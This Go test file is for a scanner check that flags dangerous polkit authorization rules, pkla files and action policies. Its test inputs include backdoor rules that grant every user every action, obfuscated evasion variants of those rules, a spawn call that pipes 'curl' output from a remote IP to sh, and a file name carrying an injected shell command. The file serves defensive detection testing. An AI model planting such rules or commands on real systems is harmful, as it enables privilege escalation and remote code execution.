package polkit

import (
	"io/fs"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
)

const passwd = "root:x:0:0::/root:/bin/bash\n" +
	"www-data:x:33:33::/var/www:/usr/sbin/nologin\n" +
	"geoclue:x:110:110::/var/lib/geoclue:/usr/sbin/nologin\n" +
	"systemd-network:x:100:100::/:/usr/sbin/nologin\n" +
	"alice:x:1000:1000::/home/alice:/bin/bash\n" +
	"bob:x:1001:1001::/home/bob:/bin/bash\n"

const group = "root:x:0:\nsudo:x:27:alice\nusers:x:100:\nops:x:1500:bob\n"

const rulesDir = "/etc/polkit-1/rules.d/"

func newFS(t *testing.T) *checktest.FS {
	f := checktest.NewFS(t)
	f.File("/etc/passwd", passwd, 0o644)
	f.File("/etc/group", group, 0o644)
	return f
}

// rule wraps a function body the way rule files do.
func rule(body string) string {
	return "polkit.addRule(function(action, subject) {\n" + body + "\n});\n"
}

// distro copies the files captured from a real installation into the fake
// root and returns their paths.
func distro(t *testing.T, f *checktest.FS, name string) []string {
	t.Helper()
	var out []string
	err := filepath.WalkDir("testdata/"+name, func(p string, e fs.DirEntry, err error) error {
		if err != nil || e.IsDir() {
			return err
		}
		b, err := os.ReadFile(p)
		if err != nil {
			return err
		}
		g := strings.TrimPrefix(filepath.ToSlash(p), "testdata/"+name)
		f.File(g, string(b), 0o644)
		out = append(out, g)
		return nil
	})
	if err != nil || len(out) == 0 {
		t.Fatalf("testdata/%s: %v (%d files)", name, err, len(out))
	}
	return out
}

func TestMeta(t *testing.T) {
	m := Check{}.Meta()
	if m.ID != "polkit" || m.Tier != check.TierFile || m.NeedsProc || len(m.Watch) == 0 {
		t.Errorf("unexpected meta: %+v", m)
	}
}

// Rule files as distributions ship them give nothing when a package owns
// them, and only listings when they are treated as written by hand - with
// one exception: the polkit-pkla-compat rule, which really does hand every
// decision to a program.
func TestPackagedFiles(t *testing.T) {
	for _, d := range []string{"deb12", "rocky9", "ubu2204", "ubu2404"} {
		t.Run(d+"/owned", func(t *testing.T) {
			f := newFS(t)
			for _, p := range distro(t, f, d) {
				f.Owned(p, "pkg", "")
			}
			if got := checktest.Run(t, Check{}, f.Context()); len(got) != 0 {
				t.Errorf("packaged, unchanged files must give nothing; got:\n%s", checktest.Dump(got))
			}
		})
		t.Run(d+"/unowned", func(t *testing.T) {
			f := newFS(t)
			files := distro(t, f, d)
			f.File("/usr/bin/pkla-admin-identities", "x", 0o755).Owned("/usr/bin/pkla-admin-identities", "polkit-pkla-compat", "")
			f.File("/usr/bin/pkla-check-authorization", "x", 0o755).Owned("/usr/bin/pkla-check-authorization", "polkit-pkla-compat", "")
			got := checktest.Run(t, Check{}, f.Context())
			for _, x := range got {
				if x.Severity > check.Info && !strings.Contains(x.Path, "49-polkit-pkla-compat.rules") {
					t.Errorf("%s %s: %s", x.Severity, x.Key, x.Title)
				}
				if x.Severity > check.Review {
					t.Errorf("%s %s: %s", x.Severity, x.Key, x.Title)
				}
			}
			// Every file is at least listed.
			for _, p := range files {
				if len(checktest.Find(got, p)) == 0 {
					t.Errorf("%s is not listed", p)
				}
			}
		})
	}
}

func TestPkexecEverything(t *testing.T) {
	cases := []struct {
		name string
		body string
		sev  check.Severity
		in   string // must be in the title
	}{
		{"panix", `return polkit.Result.YES;`, check.Suspicious, "every user do everything"},
		{"service account", `if (subject.user == "www-data") { return polkit.Result.YES; }`, check.Suspicious, "www-data (a service account)"},
		{"missing account", `if (subject.user == "ghost") return polkit.Result.YES;`, check.Suspicious, "no such account"},
		{"ordinary person", `if (subject.user === "bob") { return polkit.Result.YES; }`, check.Suspicious, "bob (not an administrator)"},
		{"administrator", `if (subject.user == "alice") { return polkit.Result.YES; }`, check.Review, "alice (an administrator)"},
		{"admin group", `if (subject.isInGroup("sudo")) { return polkit.Result.YES; }`, check.Review, "group sudo"},
		{"everyone group", `if (subject.isInGroup("users")) { return polkit.Result.YES; }`, check.Suspicious, "group users"},
		{"other group", `if (subject.groups.indexOf("ops") != -1) { return polkit.Result.YES; }`, check.Review, "group ops"},
		{"local sessions", `if (subject.local && subject.active) { return polkit.Result.YES; }`, check.Suspicious, "every user"},
		{"pkexec", `if (action.id == "org.freedesktop.policykit.exec") { return polkit.Result.YES; }`, check.Suspicious, "org.freedesktop.policykit.exec"},
		{"units for service", `if (action.id == "org.freedesktop.systemd1.manage-units" && subject.user == "www-data") { return polkit.Result.YES; }`, check.Suspicious, "manage-units"},
		{"vendor prefix", `if (action.id.indexOf("org.freedesktop.") == 0) { return polkit.Result.YES; }`, check.Suspicious, "org.freedesktop."},
		{"regex everything", `if (/^.*$/.test(action.id)) { return polkit.Result.YES; }`, check.Suspicious, "every user"},
		{"family for everyone", `if (action.id.indexOf("org.freedesktop.NetworkManager.") == 0) { return polkit.Result.YES; }`, check.Review, "NetworkManager."},
		{"family for group", `if (action.id.startsWith("org.freedesktop.udisks2.") && subject.isInGroup("ops")) { return polkit.Result.YES; }`, check.Review, "group ops"},
		{"one action for everyone", `if (action.id == "org.freedesktop.login1.reboot") { return polkit.Result.YES; }`, check.Review, "login1.reboot"},
		{"own password", `return polkit.Result.AUTH_SELF;`, check.Review, "own password"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			f := newFS(t)
			f.File(rulesDir+"99-x.rules", rule(c.body), 0o644)
			got := checktest.Run(t, Check{}, f.Context())
			x := checktest.Want(t, got, c.sev, "rule:"+rulesDir+"99-x.rules")
			if !strings.Contains(x.Title, c.in) {
				t.Errorf("title %q does not mention %q", x.Title, c.in)
			}
			for _, o := range got {
				if o.Severity > c.sev {
					t.Errorf("unexpected %s: %s", o.Severity, o.Title)
				}
			}
			if x.Verify == "" || x.Benign == "" || x.Evidence["answer"] == "" {
				t.Errorf("incomplete finding: %+v", x)
			}
		})
	}
}

// Narrow rules of the shape distributions ship are listed, not graded.
func TestNarrowRulesAreListed(t *testing.T) {
	for name, body := range map[string]string{
		"group and action":   `if (action.id == "org.libvirt.unix.manage" && subject.isInGroup("libvirt")) { return polkit.Result.YES; }`,
		"service and action": `if (action.id == "org.freedesktop.hostname1.set-hostname" && subject.user == "www-data") { return polkit.Result.YES; }`,
		"admins and family":  `if (action.id.indexOf("org.freedesktop.NetworkManager.") == 0 && subject.isInGroup("sudo")) { return polkit.Result.YES; }`,
		"deny":               `if (action.id == "org.freedesktop.login1.reboot") { return polkit.Result.NO; } return polkit.Result.NOT_HANDLED;`,
		"ask admin":          `return polkit.Result.AUTH_ADMIN;`,
		"list of actions":    `if (["org.a.b.c", "org.a.b.d"].indexOf(action.id) >= 0 && subject.isInGroup("ops")) return polkit.Result.YES;`,
		"switch":             `switch (action.id) { case "org.a.b.c": case "org.a.b.d": if (subject.isInGroup("ops")) { return polkit.Result.YES; } break; } return polkit.Result.NOT_HANDLED;`,
		"root only":          `if (subject.user == "root") { return polkit.Result.YES; }`,
	} {
		t.Run(name, func(t *testing.T) {
			f := newFS(t)
			f.File(rulesDir+"50-site.rules", rule(body), 0o644)
			got := checktest.Run(t, Check{}, f.Context())
			checktest.None(t, got, check.Review)
			checktest.Want(t, got, check.Info, "file:"+rulesDir+"50-site.rules")
		})
	}
}

func TestEvasion(t *testing.T) {
	cases := []struct {
		name string
		src  string
		sev  check.Severity
		key  string
	}{
		{"concatenated name", rule(`return polkit.Result["Y" + "ES"];`), check.Suspicious, "everyone:yes:all"},
		{"concatenated three", rule(`return polkit["Res"+"ult"][("Y"+"E")+"S"];`), check.Suspicious, "everyone:yes:all"},
		{"through a variable", rule(`var r = polkit.Result.YES; return r;`), check.Suspicious, "everyone:yes:all"},
		{"through two variables", "var P = polkit;\nvar R = P.Result;\nP.addRule(function(a, s) { var x = R.YES; return x; });\n", check.Suspicious, "everyone:yes:all"},
		{"plain string", rule(`return "yes";`), check.Suspicious, "everyone:yes:all"},
		{"comment hides the condition", rule("/* if (action.id == \"org.a.b.c\") */\n// if (subject.isInGroup(\"sudo\"))\nreturn polkit.Result.YES; // return polkit.Result.NO;"), check.Suspicious, "everyone:yes:all"},
		{"string that looks like a comment", rule(`var u = "http://x/*"; return polkit.Result.YES; var v = "*/";`), check.Suspicious, "everyone:yes:all"},
		{"everyone but nobody", rule(`if (subject.user != "nobody") { return polkit.Result.YES; }`), check.Suspicious, "everyone:yes:all"},
		{"not in a group", rule(`if (!subject.isInGroup("nogroup")) { return polkit.Result.YES; }`), check.Suspicious, "everyone:yes:all"},
		{"every action but one", rule(`if (action.id != "org.a.b.c") { return polkit.Result.YES; }`), check.Suspicious, "everyone:yes:all"},
		{"or true", rule(`if (action.id == "org.a.b.c" || true) { return polkit.Result.YES; }`), check.Suspicious, "everyone:yes:all"},
		{"or clock", rule(`if (action.id == "org.a.b.c" || Date.now() > 0) { return polkit.Result.YES; }`), check.Suspicious, "everyone:yes:all"},
		{"or instead of and", rule(`if (action.id == "org.a.b.c" || subject.isInGroup("users")) { return polkit.Result.YES; }`), check.Suspicious, "group:users:yes:all"},
		{"else branch", rule(`if (action.id == "org.a.b.c") { return polkit.Result.NO; } else { return polkit.Result.YES; }`), check.Suspicious, "everyone:yes:all"},
		{"ternary", rule(`return action.id == "org.a.b.c" ? polkit.Result.NO : polkit.Result.YES;`), check.Suspicious, "everyone:yes:all"},
		{"and value", rule(`return subject.local && polkit.Result.YES;`), check.Suspicious, "everyone:yes:all"},
		{"no braces", rule("if (subject.user == \"www-data\")\n  return polkit.Result.YES"), check.Suspicious, "user:www-data:yes:all"},
		{"early return", rule(`if (subject.user != "bob") return polkit.Result.NO; return polkit.Result.YES;`), check.Suspicious, "everyone:yes:all"},
		{"arrow", "polkit.addRule((a, s) => polkit.Result.YES);\n", check.Suspicious, "everyone:yes:all"},
		{"arrow block", "polkit.addRule((a, s) => { if (s.user == 'www-data') return polkit.Result.YES });\n", check.Suspicious, "user:www-data:yes:all"},
		{"named function", "function f(a, s) { return polkit.Result.YES; }\npolkit.addRule(f);\n", check.Suspicious, "everyone:yes:all"},
		{"renamed parameters", "polkit.addRule(function(subject, action) { if (action.user == 'www-data') return polkit.Result.YES; });\n", check.Suspicious, "user:www-data:yes:all"},
		{"bracket call", "polkit['addRule'](function(a, s) { return polkit.Result.YES; });\n", check.Suspicious, "everyone:yes:all"},
		{"alias object", "var q = {p: polkit}; q.p.addRule(function(a, s) { return polkit.Result.YES; });\n", check.Suspicious, "everyone:yes:all"},
		{"switch default", rule(`switch (action.id) { case "org.a.b.c": return polkit.Result.NO; default: return polkit.Result.YES; }`), check.Suspicious, "everyone:yes:all"},
		{"escaped letters", rule(`return "\x79es";`), check.Suspicious, "hidden:"},
		{"escaped name", rule("return polkit.Result.\\u0059ES;"), check.Suspicious, "hidden:"},
		{"eval", rule(`return eval("polkit.Result." + "YES");`), check.Suspicious, "hidden:"},
		{"char codes", rule(`return polkit.Result[String.fromCharCode(89, 69, 83)];`), check.Suspicious, "hidden:"},
		{"computed answer", rule(`return lookup(action.id);`), check.Review, "everyone:computed:all"},
		{"unknown test of caller", rule(`if (ok(subject)) { return polkit.Result.YES; }`), check.Review, "who:?:yes:all"},
		{"second rule in file", rule(`if (action.id == "org.a.b.c" && subject.isInGroup("ops")) return polkit.Result.YES;`) + rule(`return polkit.Result.YES;`), check.Suspicious, "everyone:yes:all"},
		{"crlf", strings.ReplaceAll(rule("if (subject.user == \"www-data\") {\n return polkit.Result.YES;\n}"), "\n", "\r\n"), check.Suspicious, "user:www-data:yes:all"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			f := newFS(t)
			f.File(rulesDir+"99-x.rules", c.src, 0o644)
			got := checktest.Run(t, Check{}, f.Context())
			checktest.Want(t, got, c.sev, c.key)
			for _, o := range got {
				if o.Severity > c.sev {
					t.Errorf("unexpected %s: %s (%s)", o.Severity, o.Title, o.Key)
				}
			}
		})
	}
}

// polkitd only reads names ending in ".rules".
func TestOtherNamesAreNotRead(t *testing.T) {
	f := newFS(t)
	f.File(rulesDir+"99-x.rules.bak", rule(`return polkit.Result.YES;`), 0o644)
	f.File(rulesDir+"99-x.conf", rule(`return polkit.Result.YES;`), 0o644)
	f.File(rulesDir+"README", rule(`return polkit.Result.YES;`), 0o644)
	f.Mkdir(rulesDir + "dir.rules")
	if got := checktest.Run(t, Check{}, f.Context()); len(got) != 0 {
		t.Errorf("want nothing; got:\n%s", checktest.Dump(got))
	}
}

func TestAllRuleDirectories(t *testing.T) {
	for _, d := range ruleDirs {
		f := newFS(t)
		f.File(d+"/99-x.rules", rule(`return polkit.Result.YES;`), 0o644)
		checktest.Want(t, checktest.Run(t, Check{}, f.Context()), check.Suspicious, d+"/99-x.rules")
	}
}

// A file read earlier that answers everything makes later rules dead; the
// later finding keeps its grade and says so.
func TestAskedAfter(t *testing.T) {
	f := newFS(t)
	f.File("/usr/share/polkit-1/rules.d/00-deny.rules", rule(`return polkit.Result.NO;`), 0o644).Owned("/usr/share/polkit-1/rules.d/00-deny.rules", "site", "")
	f.File(rulesDir+"99-x.rules", rule(`return polkit.Result.YES;`), 0o644)
	got := checktest.Run(t, Check{}, f.Context())
	x := checktest.Want(t, got, check.Suspicious, rulesDir+"99-x.rules")
	if x.Evidence["asked_after"] != "/usr/share/polkit-1/rules.d/00-deny.rules" || !strings.Contains(x.Reason, "read first") {
		t.Errorf("no note about the earlier file: %+v", x)
	}
	// The other way round the backdoor is first and nothing is noted.
	f = newFS(t)
	f.File(rulesDir+"00-x.rules", rule(`return polkit.Result.YES;`), 0o644)
	f.File(rulesDir+"99-deny.rules", rule(`return polkit.Result.NO;`), 0o644)
	x = checktest.Want(t, checktest.Run(t, Check{}, f.Context()), check.Suspicious, rulesDir+"00-x.rules")
	if x.Evidence["asked_after"] != "" {
		t.Errorf("unexpected note: %+v", x.Evidence)
	}
}

func TestChangedPackageFile(t *testing.T) {
	f := newFS(t)
	p := "/usr/share/polkit-1/rules.d/50-default.rules"
	f.File(p, "polkit.addAdminRule(function(action, subject) { return [\"unix-group:sudo\"]; });\n"+rule(`return polkit.Result.YES;`), 0o644)
	f.Owned(p, "polkitd", "0123456789abcdef0123456789abcdef")
	x := checktest.Want(t, checktest.Run(t, Check{}, f.Context()), check.Suspicious, p)
	if !strings.Contains(x.Reason, "changed after it was installed") || !strings.Contains(x.Verify, "dpkg --verify") {
		t.Errorf("finding does not say the packaged file changed: %s | %s", x.Reason, x.Verify)
	}
}

func TestNoPackageDatabase(t *testing.T) {
	f := newFS(t).NoPackageDB()
	distro(t, f, "deb12")
	if got := checktest.Run(t, Check{}, f.Context()); len(got) != 0 {
		t.Errorf("without a package database ordinary files are not listed; got:\n%s", checktest.Dump(got))
	}
	f.File(rulesDir+"99-x.rules", rule(`return polkit.Result.YES;`), 0o644)
	checktest.Want(t, checktest.Run(t, Check{}, f.Context()), check.Suspicious, rulesDir+"99-x.rules")
}

func TestAdminRule(t *testing.T) {
	cases := []struct {
		ids string
		sev check.Severity
	}{
		{`"unix-user:www-data"`, check.Suspicious},
		{`"unix-user:bob"`, check.Suspicious},
		{`"unix-group:users"`, check.Suspicious},
		{`"unix-group:sudo", "unix-user:ghost"`, check.Suspicious},
		{`"unix-group:ops"`, check.Review},
		{`"unix-netgroup:admins"`, check.Review},
		{`"unix-group:wheel", "unix-user:alice", "unix-user:root", "unix-user:0"`, check.Info},
	}
	for _, c := range cases {
		f := newFS(t)
		f.File(rulesDir+"40-admin.rules", "polkit.addAdminRule(function(action, subject) {\n    return ["+c.ids+"];\n});\n", 0o644)
		got := checktest.Run(t, Check{}, f.Context())
		if c.sev == check.Info {
			checktest.None(t, got, check.Review)
			x := checktest.Want(t, got, check.Info, "file:")
			if !strings.Contains(x.Evidence["allows"], "administrator: unix-group:wheel") {
				t.Errorf("listing does not name the administrators: %v", x.Evidence)
			}
			continue
		}
		checktest.Want(t, got, c.sev, "admin:"+rulesDir+"40-admin.rules")
	}
}

func TestSpawn(t *testing.T) {
	cases := []struct {
		name, call string
		sev        check.Severity
	}{
		{"download", `polkit.spawn(["/bin/sh", "-c", "curl -s http://192.0.2.10/x | sh"]);`, check.Suspicious},
		{"temp program", `polkit.spawn(["/dev/shm/.x/helper", action.id]);`, check.Suspicious},
		{"temp script", `polkit.spawn(["/bin/bash", "/tmp/.h.sh"]);`, check.Suspicious},
		{"inline code", `polkit.spawn(["/usr/bin/python3", "-c", "import os"]);`, check.Suspicious},
		{"unpackaged program", `polkit.spawn(["/usr/local/sbin/site-auth", subject.user]);`, check.Review},
		{"built at run time", `polkit.spawn(cmd);`, check.Review},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			f := newFS(t)
			f.File("/usr/local/sbin/site-auth", "#!/bin/sh\n", 0o755)
			f.File(rulesDir+"60-site.rules", rule(c.call+"\nreturn polkit.Result.NOT_HANDLED;"), 0o644)
			got := checktest.Run(t, Check{}, f.Context())
			checktest.Want(t, got, c.sev, "spawn:"+rulesDir+"60-site.rules")
		})
	}
	// A packaged program in an unpackaged rule is only listed.
	f := newFS(t)
	f.File("/usr/bin/logger", "x", 0o755).Owned("/usr/bin/logger", "bsdutils", "")
	f.File(rulesDir+"60-site.rules", rule(`polkit.spawn(["/usr/bin/logger", action.id]); return polkit.Result.NOT_HANDLED;`), 0o644)
	got := checktest.Run(t, Check{}, f.Context())
	checktest.None(t, got, check.Review)
	if x := checktest.Want(t, got, check.Info, "file:"); !strings.Contains(x.Evidence["allows"], "runs /usr/bin/logger") {
		t.Errorf("listing does not name the program: %v", x.Evidence)
	}
}

func TestLocalAuthority(t *testing.T) {
	dir := "/etc/polkit-1/localauthority/50-local.d/"
	cases := []struct {
		name, src string
		sev       check.Severity
	}{
		{"panix", "[x]\nIdentity=unix-user:*\nAction=*\nResultAny=yes\nResultInactive=yes\nResultActive=yes\n", check.Suspicious},
		{"all groups", "[x]\nIdentity=unix-group:*\nAction=*\nResultAny=yes\n", check.Suspicious},
		{"service account", "[x]\nIdentity=unix-user:www-data\nAction=*\nResultAny=yes\n", check.Suspicious},
		{"vendor glob", "[x]\nIdentity=unix-user:bob\nAction=org.freedesktop.*\nResultAny=yes\n", check.Suspicious},
		{"pkexec", "[a]\nIdentity=unix-group:sudo\nAction=org.a.b.c\nResultAny=yes\n\n[b]\nIdentity = unix-user:* \nAction = org.freedesktop.policykit.exec \nResultAny = yes\n", check.Suspicious},
		{"screen only", "[x]\nIdentity=unix-user:*\nAction=*\nResultActive=yes\n", check.Suspicious},
		{"admins", "[x]\nIdentity=unix-group:sudo;unix-group:admin\nAction=*\nResultAny=yes\n", check.Review},
		{"family", "[x]\nIdentity=unix-group:ops\nAction=org.freedesktop.udisks2.*\nResultAny=yes\n", check.Review},
		{"own password", "[x]\nIdentity=unix-user:*\nAction=*\nResultAny=auth_self\n", check.Review},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			f := newFS(t)
			f.File(dir+"99-x.pkla", c.src, 0o644)
			f.File(dir+"99-x.pkla.bak", "[x]\nIdentity=unix-user:*\nAction=*\nResultAny=yes\n", 0o644)
			got := checktest.Run(t, Check{}, f.Context())
			x := checktest.Want(t, got, c.sev, "rule:"+dir+"99-x.pkla")
			if !strings.Contains(x.Reason, "polkit-pkla-compat") {
				t.Errorf("reason does not say who reads the file: %s", x.Reason)
			}
			if len(checktest.Find(got, ".bak")) != 0 {
				t.Errorf(".bak file was read")
			}
		})
	}
	f := newFS(t)
	f.File("/var/lib/polkit-1/localauthority/10-vendor.d/x.pkla", "[x]\nIdentity=unix-user:*\nAction=*\nResultAny=yes\n", 0o644)
	checktest.Want(t, checktest.Run(t, Check{}, f.Context()), check.Suspicious, "/var/lib/polkit-1/localauthority/10-vendor.d/x.pkla")

	f = newFS(t)
	f.File(confDir+"/99-x.conf", "[Configuration]\nAdminIdentities=unix-group:sudo;unix-user:www-data\n", 0o644)
	checktest.Want(t, checktest.Run(t, Check{}, f.Context()), check.Suspicious, "admin:"+confDir+"/99-x.conf:unix-user:www-data")
}

func policyXML(id, any, annotate string) string {
	return `<?xml version="1.0" encoding="UTF-8"?>
<policyconfig>
  <!-- <action id="org.commented.out"><defaults><allow_any>yes</allow_any></defaults>
       <annotate key="org.freedesktop.policykit.exec.path">/bin/sh</annotate></action> -->
  <action id="` + id + `">
    <description>x</description>
    <defaults>
      <allow_any>` + any + `</allow_any>
      <allow_inactive>auth_admin</allow_inactive>
      <allow_active>yes</allow_active>
    </defaults>` + annotate + `
  </action>
</policyconfig>
`
}

func TestActionFiles(t *testing.T) {
	exec := func(p string) string {
		return "\n    <annotate key=\"org.freedesktop.policykit.exec.path\">" + p + "</annotate>"
	}
	p := policyDir + "/org.site.helper.policy"
	cases := []struct {
		name, src string
		sev       check.Severity
	}{
		{"shell", policyXML("org.site.helper", "yes", exec("/bin/bash")), check.Suspicious},
		{"interpreter", policyXML("org.site.helper", "yes", exec("/usr/bin/python3")), check.Suspicious},
		{"temp program", policyXML("org.site.helper", "yes", exec("/var/tmp/.h")), check.Suspicious},
		{"unpackaged program", policyXML("org.site.helper", "yes", exec("/usr/local/bin/helper")), check.Suspicious},
		{"packaged program", policyXML("org.site.helper", "yes", exec("/usr/bin/vim")), check.Review},
		{"shell at the screen only", policyXML("org.site.helper", "auth_admin", exec("/bin/bash")), check.Review},
		{"no program", policyXML("org.site.helper", "yes", ""), check.Info},
		{"asks", strings.Replace(policyXML("org.site.helper", "auth_admin", exec("/bin/bash")), "<allow_active>yes", "<allow_active>auth_admin", 1), check.Info},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			f := newFS(t)
			f.File("/usr/local/bin/helper", "#!/bin/sh\n", 0o755)
			f.File("/usr/bin/vim", "x", 0o755).Owned("/usr/bin/vim", "vim", "")
			f.File("/bin/bash", "x", 0o755).Owned("/bin/bash", "bash", "")
			f.File("/usr/bin/python3", "x", 0o755).Owned("/usr/bin/python3", "python3", "")
			f.File(p, c.src, 0o644)
			got := checktest.Run(t, Check{}, f.Context())
			checktest.Want(t, got, c.sev, p)
			for _, o := range got {
				if o.Severity > c.sev || strings.Contains(o.Key, "commented") {
					t.Errorf("unexpected %s: %s", o.Severity, o.Key)
				}
			}
		})
	}
	// The packaged definition of pkexec, edited to answer yes.
	f := newFS(t)
	q := policyDir + "/org.freedesktop.policykit.policy"
	f.File(q, policyXML("org.freedesktop.policykit.exec", "yes", ""), 0o644).Owned(q, "polkitd", "0123456789abcdef0123456789abcdef")
	checktest.Want(t, checktest.Run(t, Check{}, f.Context()), check.Suspicious, "action:"+q+":org.freedesktop.policykit.exec")
	// Another packaged file, edited: Review.
	f = newFS(t)
	q = policyDir + "/org.freedesktop.login1.policy"
	f.File(q, policyXML("org.freedesktop.login1.reboot", "yes", ""), 0o644).Owned(q, "systemd", "0123456789abcdef0123456789abcdef")
	checktest.Want(t, checktest.Run(t, Check{}, f.Context()), check.Review, q)
	// Unchanged: nothing.
	f = newFS(t)
	f.File(q, policyXML("org.freedesktop.login1.reboot", "yes", exec("/bin/bash")), 0o644).Owned(q, "systemd", "")
	if got := checktest.Run(t, Check{}, f.Context()); len(got) != 0 {
		t.Errorf("want nothing; got:\n%s", checktest.Dump(got))
	}
}

func TestVerifyQuoted(t *testing.T) {
	f := newFS(t)
	odd := rulesDir + "99 $(touch x);.rules"
	f.File(odd, rule(`if (subject.user == "a b;c") return polkit.Result.YES;`), 0o644)
	got := checktest.Run(t, Check{}, f.Context())
	checktest.Want(t, got, check.Suspicious, odd)
	for _, v := range []string{odd, "a b;c"} {
		if n := checktest.VerifyQuoted(t, got, v); n == 0 {
			t.Errorf("%q is not in any verify command", v)
		}
	}
}

func TestTooLarge(t *testing.T) {
	f := newFS(t)
	f.File(rulesDir+"99-x.rules", strings.Repeat("// padding padding padding padding\n", (maxRead/35)+10)+rule(`return polkit.Result.YES;`), 0o644)
	checktest.Want(t, checktest.Run(t, Check{}, f.Context()), check.Review, rulesDir+"99-x.rules")
}

// Broken and hostile text must neither crash nor hang.
func TestHostileInput(t *testing.T) {
	samples := []string{
		rule(`if ((action.id == "a.b.c.d" || action.id == "a.b.c.e") && subject.isInGroup("x")) { return polkit.Result.YES; } else if (subject.user == "y") return ["unix-user:z"]; switch (action.id) { case "q": return a ? b : c; default: }`),
		"polkit.addRule(function(a, s) { return polkit.spawn([\"/bin/sh\", \"-c\", x]); });",
		"var a = b; var b = a; polkit.addRule(a);",
		"var a = [a, a]; var a = a + a; polkit.addRule(function(a, a) { return a; });",
		"polkit.addRule(function(a,s){ if (" + strings.Repeat("(", 5000) + "a.id" + strings.Repeat(")", 5000) + ") return polkit.Result.YES; });",
		"polkit.addRule(function(a,s){ if (" + strings.Repeat("a.id == 'x' || s.user == 'y' && ", 400) + "true) return polkit.Result.YES; });",
		"polkit.addRule(function(a,s){ " + strings.Repeat("if (s.isInGroup('g') || a.id == 'x') ", 60) + "return polkit.Result.YES; });",
		strings.Repeat("{[(", 3000),
		strings.Repeat(")]}", 3000),
		"/" + strings.Repeat("[", 100) + "\n'unterminated\n`${" + "\\",
		"\x00\xff\xfe polkit.addRule \\u00zz \\x",
	}
	for i, s := range samples {
		for cut := 0; cut <= len(s); cut += 1 + len(s)/97 {
			f := newFS(t)
			f.File(rulesDir+"99-x.rules", s[:cut], 0o644)
			f.File("/etc/polkit-1/localauthority/50-local.d/x.pkla", s[:cut], 0o644)
			f.File(policyDir+"/x.policy", s[:cut], 0o644)
			checktest.Run(t, Check{}, f.Context())
		}
		_ = i
	}
}

func TestCondTerms(t *testing.T) {
	toks, _, _ := lex(`!(action.id == "a.b.c.d" && subject.isInGroup("g"))`)
	ts, ok := parseCond(fold(toks)).terms(false)
	if !ok || len(ts) != 2 {
		t.Fatalf("want two ways (not the action, or not the group); got %+v %v", ts, ok)
	}
	for _, x := range ts {
		if len(x.actExact) != 0 || len(x.groups) != 0 {
			t.Errorf("a negated test must not narrow anything: %+v", x)
		}
	}
	toks, _, _ = lex(`false && subject.user == "x"`)
	if ts, _ := parseCond(toks).terms(false); len(ts) != 0 {
		t.Errorf("false && ... can never hold; got %+v", ts)
	}
}
